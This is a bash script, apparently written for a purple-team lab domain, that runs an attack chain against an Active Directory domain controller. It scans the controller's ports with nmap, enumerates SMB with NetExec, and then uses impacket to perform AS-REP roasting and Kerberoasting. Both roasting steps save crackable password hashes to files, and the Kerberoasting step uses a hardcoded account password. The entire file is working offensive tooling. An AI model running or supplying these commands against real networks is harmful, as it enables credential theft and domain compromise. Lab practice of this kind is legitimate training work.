#!/bin/bash
TARGET_DC="172.20.20.10"
DOMAIN="PURPLE.LAB"

echo "[*] Step 1: Performing Recon & Port Scan against Target DC ($TARGET_DC)..."
nmap -Pn -p 53,88,135,139,389,445,464,636,3268,3269 -sV $TARGET_DC

echo ""
echo "[*] Step 2: Querying Domain Info using NetExec..."
netexec smb $TARGET_DC

echo ""
echo "[*] Step 3: Executing AS-REP Roasting (No Pre-Auth check)..."
python3 -m impacket.examples.GetNPUsers "$DOMAIN/" -usersfile /workspace/attacks/userlist.txt -format hashcat -outputfile /workspace/asrep_hashes.txt -dc-ip $TARGET_DC -no-pass

echo ""
echo "[*] Step 4: Executing Kerberoasting against Service Principal Names..."
python3 -m impacket.examples.GetUserSPNs "$DOMAIN/jdoe:Summer2026!" -request -dc-ip $TARGET_DC -outputfile /workspace/kerberoast_hashes.txt || echo "[!] Check credentials or domain binding"
